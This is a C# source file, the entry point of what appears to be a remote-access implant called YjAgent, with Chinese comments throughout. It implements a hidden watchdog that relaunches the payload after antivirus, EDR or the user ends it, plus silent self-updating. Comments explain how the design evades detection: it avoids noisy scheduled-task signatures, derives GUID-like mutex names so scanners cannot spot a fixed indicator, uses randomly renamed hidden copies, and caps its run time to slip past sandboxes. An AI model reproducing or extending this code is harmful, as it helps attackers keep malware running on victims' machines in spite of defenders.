// 自动拆分自 YjAgent.cs（1.0.7）：程序入口
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public static class Program
    {
        /// <summary>单实例 Mutex 句柄。AutoReside 迁移前必须先把它放掉，
        /// 否则隐藏副本启动时抢不到锁会直接退出。</summary>
        public static Mutex Instance = null;
        internal static string UpdatedFrom = "";

        // ------------------------------------------------------------ 看门狗 --
        // 两层看门狗，解决两类不同的掉线：
        //
        //   ① 进程内（Agent.GuardLoop + SessionLoop 的心跳看门狗）
        //      「进程还活着但会话卡住 / 心跳停滞」→ 断链重连。进程一死它自己
        //      也死。
        //
        //   ② 进程外（本节的 /wd 模式）
        //      「进程本身没了」→ 重新拉起。HKCU\Run 与计划任务 onlogon 只覆盖
        //      开机/登录那一个时间点，运行期被结束之后没有任何东西拉它回来。
        //
        // 不用计划任务 /sc minute /mo 1 做这一层：那会在计划任务库里留下一个
        // 每分钟触发的条目，既是极响的静态特征，也会让任务计划程序每分钟拉起
        // 一个立刻退出的进程。看门狗是纯进程形态，零注册表、零计划任务、
        // 零启动项，落地即生效。

        const string WdArg = "/wd";

        static bool IsWatchdog(string[] args)
        {
            if (args == null) return false;
            for (int i = 0; i < args.Length; i++)
                if (args[i] != null && string.Equals(args[i], WdArg, StringComparison.Ordinal))
                    return true;
            return false;
        }

        /// <summary>F1：识别 /updated_from 标记；/update 模式先等旧进程退出再原子替换目标 exe。</summary>
        static bool HandleUpdateArgs(string[] args)
        {
            if (args == null) return false;
            for (int i = 0; i + 1 < args.Length; i++)
                if (args[i] == "/updated_from" && args[i + 1].Length > 0)
                    UpdatedFrom = args[i + 1];
            if (args.Length < 3 || args[0] != "/update") return false;
            string target = args[1];
            int oldPid = 0;
            int.TryParse(args[2], out oldPid);
            string uid = args.Length > 3 ? args[3] : "";
            try
            {
                if (oldPid > 0)
                {
                    Process old = null;
                    try { old = Process.GetProcessById(oldPid); }
                    catch (Exception) { }
                    if (old != null) { try { old.WaitForExit(15000); } catch (Exception) { } }
                }
            }
            catch (Exception) { }
            try { if (File.Exists(target)) File.Copy(target, target + ".yjbak", true); }
            catch (Exception) { }
            string self = Util.SelfPath();
            bool copied = false;
            for (int i = 0; i < 50 && !copied; i++)
            {
                try { File.Copy(self, target, true); copied = true; }
                catch (Exception) { Thread.Sleep(300); }
            }
            if (copied)
            {
                try
                {
                    string a = uid.Length > 0 ? "/updated_from \"" + uid + "\"" : "";
                    var psi = new ProcessStartInfo(target, a);
                    psi.UseShellExecute = false;
                    psi.CreateNoWindow = true;
                    try { psi.WorkingDirectory = Path.GetDirectoryName(target); } catch (Exception) { }
                    Process p = Process.Start(psi);
                    if (p != null) return true;
                }
                catch (Exception ex)
                {
                    if (Cfg.Debug) { try { File.AppendAllText(Path.Combine(Path.GetTempPath(), "yj_cs.log"), "update restart target: " + ex.Message + "\r\n"); } catch (Exception) { } }
                }
                // 新 target 已启动但拉起失败：用备份恢复旧版本，避免磁盘上
                // 留下一个没有运行过的新文件让下次重启撞上。
                try { if (File.Exists(target + ".yjbak")) File.Copy(target + ".yjbak", target, true); } catch (Exception) { }
            }
            // 复制/拉起失败时绝不写 UpdatedFrom：否则服务端会按「新版本已上线」
            // 标记 done，而磁盘 target 其实还是旧版；下次重启即回退。
            return false;
        }

        static void CleanupUpdateNew()
        {
            try
            {
                string p = Util.SelfPath() + ".new";
                for (int i = 0; i < 10 && File.Exists(p); i++)
                {
                    try { File.Delete(p); } catch (Exception) { Thread.Sleep(200); }
                }
            }
            catch (Exception) { }
        }

        /// <summary>
        /// 看门狗主体：盯住「本 build 是否还有活实例」，没了就重新拉起。
        /// </summary>
        static void WatchdogMain()
        {
            // 启动目标：优先用「当前驻留副本」，而不是看门狗自己的镜像路径。
            //
            // 迁移之后主实例换了位置，原始文件可能已被删。死盯自己启动时那个
            // 路径，拉起的是即将被弃用的旧文件，它跑起来会再复制一份到驻留
            // 目录、再撞单实例锁退出，形成每 15 秒一次的进程创建风暴。
            // 每轮重算，迁移完成后自动跟上新位置。
            string self = Executor.PersistTarget();
            if (self.Length == 0) self = Util.SelfPath();
            if (string.IsNullOrEmpty(self) || !File.Exists(self)) return;

            // 停止信号必须在进入循环之前就打开并一直持有。
            //
            // 命名事件对象是「最后一个句柄关闭即销毁」的内核对象。每次检查时
            // 才 OpenExisting → Dispose 的话，主进程被 kill 后对象已不存在，
            // StopRequested() 只会返回「未要求停止」，看门狗 15 秒后把刚被
            // kill 掉的载荷又拉起来，kill 失效。长期持有句柄，对象生命周期与
            // 看门狗对齐，Set() 过的状态会保留到看门狗自己退出。
            EventWaitHandle stop = null;
            try
            {
                stop = new EventWaitHandle(false, EventResetMode.ManualReset, Util.WdStopName());
            }
            catch (Exception) { }

            // 看门狗单实例：谁先抢到 WdMutex 谁留下，后到的立刻退出。
            // 判重放在这里而不是主进程里，主进程每次重连都会调
            // StartWatchdog()，靠主进程判重会让「主进程被结束后锁自动释放」
            // 变成一个新看门狗的诞生机会，几代之后满机器都是看门狗。
            Mutex wdLock = null;
            try
            {
                bool created;
                wdLock = new Mutex(true, Util.WdMutexName(), out created);
                if (!created)
                {
                    // 已有看门狗在跑。等它退出（持有者退出后锁会释放），
                    // 拿到就继续，拿不到就说明它还活着，直接退出。
                    if (!wdLock.WaitOne(0, false))
                    {
                        try { wdLock.Dispose(); } catch (Exception) { }
                        try { if (stop != null) stop.Close(); } catch (Exception) { }
                        return;
                    }
                }
            }
            catch (AbandonedMutexException)
            {
                // 上一任看门狗被强杀，锁归我们了，继续。
            }
            catch (Exception) { }

            // 不用「盯 pid」或「按进程名找同族」：
            //   AutoReside 迁移后主实例换了 pid，隐藏副本还改了文件名
            //   （PickResideName 随机名），两者都对不上，看门狗会以为主进程死
            //   了，去拉那个即将被弃用的原始文件，拉起 → 撞单实例锁 → 立刻退出
            //   → 15 秒后再拉，变成每 15 秒一次进程创建事件，EDR 秒发现。
            //
            // 唯一跨代际稳定的是「单实例 Mutex」（由 build_id 派生）：它被持有
            // 就说明本 build 有活实例在跑，不管 pid、名字、启动目录。
            int fails = 0;

            // 上限 7 天：避免样本被分析时在沙箱里永久驻留，也给「操作员已手动
            // 清理」留一个自然收敛点。
            // 计时口径必须是墙钟：Environment.TickCount 在休眠期间冻结，
            // 一台每天合盖 8 小时的笔记本实际要跑 10.5 天才走完这 7 天。
            DateTime wdDeadline = DateTime.UtcNow.AddDays(7);

            // 循环内所有退出点一律用 break 而不是 return：wdLock 是内核
            // Mutex，进程退出时 OS 会兜底释放，但「主实例短暂消失后又恢复」这
            // 条路径上，看门狗若 return 掉就再也不会被拉起（主进程只在启动时
            // StartWatchdog 一次），于是「第一次被结束能自动恢复，第二次不
            // 行」。统一在循环末尾清理。
            while (DateTime.UtcNow < wdDeadline)
            {
                Thread.Sleep(15000);
                if (stop != null && stop.WaitOne(0)) break;
                if (InstanceAlive()) { fails = 0; continue; }

                // 实例没了。等一下再确认，避开「AutoReside 迁移」的正常空窗
                // （旧实例 Exit → 新副本抢锁，中间只有几十毫秒到几秒）。
                Thread.Sleep(5000);
                if (stop != null && stop.WaitOne(0)) break;
                if (InstanceAlive()) continue;

                // 第二次确认：迁移可能刚完成、新副本还在初始化。
                Thread.Sleep(5000);
                if (stop != null && stop.WaitOne(0)) break;
                if (InstanceAlive()) continue;

                int np = SpawnSelf(self, "");
                if (np > 0)
                {
                    fails = 0;
                    continue;
                }
                // 拉不起来：下一轮重新解析驻留路径（可能迁移刚改了名）
                self = Executor.PersistTarget();
                if (self.Length == 0) self = Util.SelfPath();
                if (string.IsNullOrEmpty(self) || !File.Exists(self)) break;
                fails++;
                if (fails >= 5) break;   // 连续拉不起来（文件被隔离？），安静退出
                Thread.Sleep(30000);
            }
            // 统一清理：先放停止事件句柄，再放看门狗锁。
            // 顺序无所谓，但必须都放，漏放 wdLock 会让下一次看门狗
            // 启动时 WaitOne(0) 拿不到（句柄还在本进程里），直接退出，
            // 进程外保护静默失效。
            try { if (stop != null) stop.Close(); } catch (Exception) { }
            try { if (wdLock != null) wdLock.Dispose(); } catch (Exception) { }
        }

        /// <summary>本 build 是否还有活实例（以单实例 Mutex 是否被持有为准）。</summary>
        static bool InstanceAlive()
        {
            Mutex probe = null;
            try
            {
                probe = Mutex.OpenExisting(Util.MutexName());
            }
            catch (WaitHandleCannotBeOpenedException) { return false; }   // 对象都没了
            catch (Exception) { return false; }
            try
            {
                // WaitOne(0) 成功 == 没人持有 == 实例已死。
                // 注意必须立刻 ReleaseMutex：本进程只是探测，不该长期占着它，
                // 否则真正的实例反而抢不到锁。
                bool acquired = probe.WaitOne(0, false);
                if (acquired)
                {
                    try { probe.ReleaseMutex(); } catch (Exception) { }
                    return false;
                }
                return true;
            }
            catch (AbandonedMutexException)
            {
                // 上一任持有者是被强杀的，说明实例确实已经不在了。
                try { probe.ReleaseMutex(); } catch (Exception) { }
                return false;
            }
            catch (Exception) { return true; }   // 探测失败时保守认为还活着，避免乱拉
            finally
            {
                try { if (probe != null) probe.Dispose(); } catch (Exception) { }
            }
        }

        /// <summary>以「脱离父进程」的方式启动同一份文件，返回新 pid（失败返回 0）。</summary>
        internal static int SpawnSelf(string exe, string extraArgs)
        {
            try
            {
                var psi = new ProcessStartInfo(exe);
                // UseShellExecute=false 才能保证扩展名不参与决策（按 PE 直接加载）。
                psi.UseShellExecute = false;
                psi.CreateNoWindow = true;
                // WorkingDirectory 传空串会让 Process.Start 抛
                // InvalidOperationException，而 GetDirectoryName 对「不带目录的
                // 相对路径」返回的正是空串。看门狗会把这种失败当成「文件被隔离
                // 了」，累计 5 次后安静退出，「自动恢复」永久失效且无日志。
                // 空串时不设，让子进程继承当前目录。
                string wd = Path.GetDirectoryName(exe);
                if (!string.IsNullOrEmpty(wd)) psi.WorkingDirectory = wd;
                if (!string.IsNullOrEmpty(extraArgs)) psi.Arguments = extraArgs;
                using (Process p = Process.Start(psi))
                {
                    if (p == null) return 0;
                    return p.Id;
                }
            }
            catch (Exception ex) { Agent.Log("spawn: " + ex.GetType().Name + ": " + ex.Message); return 0; }
        }

        // ---------------------------------------------------- 看门狗的启停 --

        /// <summary>
        /// 建立「停止」事件，并强制复位。
        ///
        /// 必须显式 Reset()：命名内核对象跨进程持久，`new EventWaitHandle
        /// (false, ...)` 在对象已存在时会忽略 initialState、保留原状态。
        /// 上一代实例被 kill 时 Set 过的停止信号会一直留着，操作员重新投递
        /// 载荷之后，它拉起的看门狗一进去就看到「已要求停止」，立刻退出，
        /// 这一代等于没有进程外保护。表现是「第一次能用，被 kill 过一次之后
        /// 就再也不自动恢复」。
        /// </summary>
        internal static void ArmStopSignal()
        {
            try
            {
                using (EventWaitHandle h = new EventWaitHandle(false, EventResetMode.ManualReset,
                                                               Util.WdStopName()))
                    h.Reset();
            }
            catch (Exception) { }
        }

        /// <summary>
        /// 置位停止信号：告诉看门狗「这次是真下线，别再拉我」。
        /// kill / selfdestruct 必须调它，否则 15 秒后机器又活了。
        /// </summary>
        internal static void DisarmWatchdog()
        {
            try
            {
                using (EventWaitHandle h = new EventWaitHandle(false, EventResetMode.ManualReset,
                                                               Util.WdStopName()))
                    h.Set();
            }
            catch (Exception) { }
        }

        /// <summary>
        /// 拉起进程外看门狗（同一份文件、参数 /wd）。
        ///
        /// 这里不抢 WdMutex：判重由看门狗自己负责（谁先抢到谁活）。在主进程里
        /// 抢的话，主进程被结束的瞬间锁就释放，新拉起的看门狗会认为「没有别
        /// 人」再起一个，每重启一代就多一个看门狗，十几次之后一台机器上躺着
        /// 一堆同名常驻进程。
        /// </summary>
        internal static void StartWatchdog()
        {
            try
            {
                string self = Util.SelfPath();
                if (string.IsNullOrEmpty(self) || !File.Exists(self)) return;
                SpawnSelf(self, WdArg);
            }
            catch (Exception ex) { Agent.Log("watchdog: " + ex.GetType().Name); }
        }

        [STAThread]
        public static void Main(string[] args)
        {
            if (HandleUpdateArgs(args)) return;
            if (UpdatedFrom.Length > 0)
            {
                var cu = new Thread(CleanupUpdateNew);
                cu.IsBackground = true;
                cu.Start();
            }
            // 看门狗模式：/wd。由主进程跑起来之后自己拉起，只做一件事：
            // 盯着「本 build 是否还有活实例」，没有就把同一份文件重新拉起来。
            //
            // 持久化（HKCU\Run / 计划任务 onlogon）只覆盖开机 / 登录这一个时间
            // 点。进程在运行中被杀软结束、被 AccessViolationException 掀掉、
            // 被用户手动结束之后没有任何东西拉它回来，只能等下次重启，这正是
            // 「载荷跑着跑着自己下线，连重启都没有」的现场表现。
            // 进程内线程级看门狗（GuardLoop）对此无能为力：进程死了它自己也死。
            if (IsWatchdog(args))
            {
                WatchdogMain();
                return;
            }

            // 单实例：计划任务每 5 分钟拉一次，重复实例必须立刻退出，否则同一
            // build_id 会在服务端反复顶掉自己的 TCP 连接。
            //
            // Mutex 名不能带 "YjCS" 这种固定前缀，那是稳定 IOC，扫描器遍历
            // \BaseNamedObjects 就能一次性发现所有同族样本。改成由 build_id
            // 派生、形似 GUID 的名字，互斥语义不变，对外看不出同族。
            bool created;
            Mutex m = new Mutex(true, Util.MutexName(), out created);
            Instance = m;
            using (m)
            {
                if (!created)
                {
                    // 迁移竞态：created=false 只说明「同名对象已存在」，不等于
                    // 「有活实例」。AutoReside 的时序是 ReleaseMutex → Dispose
                    // → Process.Start → Exit，ReleaseMutex 只放弃所有权、对象
                    // 要等 Dispose 关掉最后一个句柄才消失，子进程若落在这几毫秒
                    // 内就会拿到 created=false，老代码直接 return，于是迁移完成、
                    // 文件与注册表都在，却没有任何进程在跑。
                    //
                    // 给 3 秒宽限用 WaitOne(0) 抢所有权：父进程已退或正在退就能
                    // 拿到，真有重复实例在跑则抢不到、安静退出。
                    // 父进程被强杀时抛 AbandonedMutexException，该异常本身即代表
                    // 所有权已移交，必须当作成功。
                    bool got = false;
                    for (int i = 0; i < 30 && !got; i++)
                    {
                        Thread.Sleep(100);
                        try { if (m.WaitOne(0, false)) got = true; }
                        catch (AbandonedMutexException) { got = true; }
                        catch (Exception) { }
                    }
                    if (!got)
                    {
                        Agent.Log("single-instance: 已有活实例，退出");
                        return;
                    }
                }
                try
                {
                    // 主实例就绪：先立停止信号（未置位），再拉起进程外看门狗。
                    // 顺序不能反：看门狗起来后立刻 OpenExisting(停止信号)，信号
                    // 不存在时它只当作「未要求停止」继续盯人，这不致命；但 kill
                    // 恰好落在这个窗口里，停止信号就没人接，看门狗会把刚被 kill
                    // 的主进程又拉起来。
                    ArmStopSignal();
                    StartWatchdog();

                    new Agent().Run();
                }
                catch (Exception ex)
                {
                    if (Cfg.Debug)
                    {
                        try
                        {
                            File.AppendAllText(Path.Combine(Path.GetTempPath(), "yj_cs.log"),
                                "fatal: " + ex + "\r\n");
                        }
                        catch (Exception) { }
                    }
                }
            }
        }
    }
}
